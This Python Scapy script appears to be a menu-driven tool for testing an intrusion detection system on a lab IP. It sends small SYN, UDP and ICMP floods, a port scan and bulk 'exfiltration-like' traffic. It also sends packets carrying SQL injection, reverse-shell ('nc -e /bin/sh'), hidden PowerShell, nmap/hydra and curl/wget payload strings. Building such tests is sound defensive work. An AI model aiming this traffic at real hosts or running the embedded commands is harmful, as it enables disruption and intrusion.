import socket
import time
import random
import sys

try:
    from scapy.all import IP, TCP, UDP, ICMP, Raw, send
except ImportError:
    print("Scapy not installed. Run: pip install scapy")
    sys.exit(1)


TARGET_IP = "192.168.56.10"   # Change to your lab target IP if needed
TEST_PORT = 8080          # Dummy target port for payload tests


def banner(title):
    print("\n" + "=" * 60)
    print(title)
    print("=" * 60)


def send_payload_tcp(payload: str, dport: int = TEST_PORT, count: int = 3):
    for _ in range(count):
        pkt = IP(dst=TARGET_IP) / TCP(dport=dport, flags="PA") / Raw(load=payload.encode())
        send(pkt, verbose=False)
        time.sleep(0.2)


def syn_flood_test(count=30, dport=80):
    banner("Testing SYN flood detection")
    for _ in range(count):
        sport = random.randint(1024, 65535)
        pkt = IP(dst=TARGET_IP) / TCP(sport=sport, dport=dport, flags="S")
        send(pkt, verbose=False)
    print(f"Sent {count} SYN packets")


def udp_flood_test(count=40, dport=53):
    banner("Testing UDP flood detection")
    for _ in range(count):
        sport = random.randint(1024, 65535)
        pkt = IP(dst=TARGET_IP) / UDP(sport=sport, dport=dport) / Raw(load=b"LAB_TEST")
        send(pkt, verbose=False)
    print(f"Sent {count} UDP packets")


def icmp_flood_test(count=25):
    banner("Testing ICMP flood detection")
    for _ in range(count):
        pkt = IP(dst=TARGET_IP) / ICMP()
        send(pkt, verbose=False)
    print(f"Sent {count} ICMP packets")


def port_scan_test(start_port=20, end_port=40):
    banner("Testing port scan detection")
    for port in range(start_port, end_port):
        pkt = IP(dst=TARGET_IP) / TCP(dport=port, flags="S")
        send(pkt, verbose=False)
        time.sleep(0.05)
    print(f"Scanned ports {start_port} to {end_port - 1}")


def brute_force_pattern_test(port=22, attempts=25):
    banner("Testing brute force pattern detection")
    for _ in range(attempts):
        sport = random.randint(1024, 65535)
        pkt = IP(dst=TARGET_IP) / TCP(sport=sport, dport=port, flags="S")
        send(pkt, verbose=False)
        time.sleep(0.1)
    print(f"Sent {attempts} repeated login-like connection attempts to port {port}")


def exfiltration_like_test(chunks=20, chunk_size=20000, dport=443):
    banner("Testing possible exfiltration detection")
    payload = b"A" * chunk_size
    for _ in range(chunks):
        pkt = IP(dst=TARGET_IP) / TCP(dport=dport, flags="PA") / Raw(load=payload)
        send(pkt, verbose=False)
        time.sleep(0.05)
    print(f"Sent {chunks * chunk_size} bytes of outbound-like payload")


def unknown_anomaly_test():
    banner("Testing unknown anomalous attack detection")
    # Mix behaviors that may not fit a single clean known signature
    for i in range(15):
        dport = random.choice([81, 2222, 3307, 5000, 7000, 9001, 12345])
        pkt = IP(dst=TARGET_IP) / UDP(dport=dport) / Raw(load=b"STRANGE_BEHAVIOR_TEST")
        send(pkt, verbose=False)

    for i in range(12):
        dport = random.choice([4444, 5555, 6666, 7777, 8888])
        pkt = IP(dst=TARGET_IP) / TCP(dport=dport, flags="S")
        send(pkt, verbose=False)

    for i in range(8):
        pkt = IP(dst=TARGET_IP) / ICMP()
        send(pkt, verbose=False)

    print("Sent mixed unusual traffic pattern")


def sql_injection_pattern_test():
    banner("Testing SQL injection signature detection")
    payloads = [
        "id=1' OR 1=1 --",
        "UNION SELECT username,password FROM users",
        "DROP TABLE accounts"
    ]
    for payload in payloads:
        send_payload_tcp(payload, dport=80, count=2)
    print("Sent SQLi-like payload strings")


def reverse_shell_pattern_test():
    banner("Testing reverse shell signature detection")
    payloads = [
        "/bin/sh -i",
        "nc -e /bin/sh 127.0.0.1 4444",
        "powershell -nop -w hidden"
    ]
    for payload in payloads:
        send_payload_tcp(payload, dport=4444, count=2)
    print("Sent reverse-shell-like payload strings")


def scanner_pattern_test():
    banner("Testing scanner / recon signature detection")
    payloads = [
        "nmap -sS -T4 127.0.0.1",
        "masscan 127.0.0.1 -p1-1000",
        "hydra -l admin -P passwords.txt ssh://127.0.0.1"
    ]
    for payload in payloads:
        send_payload_tcp(payload, dport=8080, count=2)
    print("Sent scanner/bruteforce tool keywords")


def suspicious_payload_test():
    banner("Testing suspicious payload detection")
    payloads = [
        "<script>alert('xss')</script>",
        "wget http://example/test.sh",
        "curl http://example/payload"
    ]
    for payload in payloads:
        send_payload_tcp(payload, dport=8080, count=2)
    print("Sent suspicious payload strings")


def menu():
    print("\nChoose a test:")
    print("1. SQL injection pattern")
    print("2. Reverse shell pattern")
    print("3. Nmap / Hydra / scanner pattern")
    print("4. Suspicious payloads")
    print("5. SYN flood")
    print("6. UDP flood")
    print("7. ICMP flood")
    print("8. Port scan")
    print("9. Brute force pattern")
    print("10. Possible exfiltration")
    print("11. Unknown anomalous attack")
    print("12. Run all")
    print("0. Exit")


def run_all():
    sql_injection_pattern_test()
    time.sleep(2)
    reverse_shell_pattern_test()
    time.sleep(2)
    scanner_pattern_test()
    time.sleep(2)
    suspicious_payload_test()
    time.sleep(2)
    syn_flood_test()
    time.sleep(2)
    udp_flood_test()
    time.sleep(2)
    icmp_flood_test()
    time.sleep(2)
    port_scan_test()
    time.sleep(2)
    brute_force_pattern_test()
    time.sleep(2)
    exfiltration_like_test()
    time.sleep(2)
    unknown_anomaly_test()


if __name__ == "__main__":
    while True:
        menu()
        choice = input("Enter choice: ").strip()

        if choice == "1":
            sql_injection_pattern_test()
        elif choice == "2":
            reverse_shell_pattern_test()
        elif choice == "3":
            scanner_pattern_test()
        elif choice == "4":
            suspicious_payload_test()
        elif choice == "5":
            syn_flood_test()
        elif choice == "6":
            udp_flood_test()
        elif choice == "7":
            icmp_flood_test()
        elif choice == "8":
            port_scan_test()
        elif choice == "9":
            brute_force_pattern_test()
        elif choice == "10":
            exfiltration_like_test()
        elif choice == "11":
            unknown_anomaly_test()
        elif choice == "12":
            run_all()
        elif choice == "0":
            break
        else:
            print("Invalid choice")